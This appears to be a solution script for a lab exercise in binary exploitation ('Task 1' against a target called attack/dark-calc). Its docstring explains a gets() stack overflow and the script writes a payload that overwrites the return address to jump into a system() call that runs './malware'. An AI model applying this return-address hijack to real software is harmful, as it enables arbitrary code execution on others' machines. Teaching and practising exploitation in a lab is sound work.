#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

Exploit: input() reads the expression with gets() into a 16-byte buffer
at rbp-0x10. We overflow the buffer, overwrite the saved rbp and the
return address. input() first copies the expression into the global
command_buf (strcpy), so command_buf holds "./malware". The return
address is redirected to 0x401a6b inside eval(): the instruction right
before the system() call, which re-loads rdi = command_buf and invokes
system(command_buf). This skips the string wrapping logic, so the shell
runs ./malware directly and prints the detonation message.

Payload layout (offsets from the expression buffer):
  [0 .. 9]   "./malware\\x00"        command for system()
  [10 .. 15] "A" * 6                 padding to fill the 16-byte buffer
  [16 .. 23] "B" * 8                 saved rbp (overwritten, unused)
  [24 .. 31] 0x401a6b                return address -> system(command_buf)
"""
import struct
import sys

payload = (
    b"./malware\x00"
    + b"A" * (16 - len(b"./malware\x00"))
    + b"B" * 8
    + struct.pack("<Q", 0x401A6B)
    + b"\n"
)

sys.stdout.buffer.write(payload)
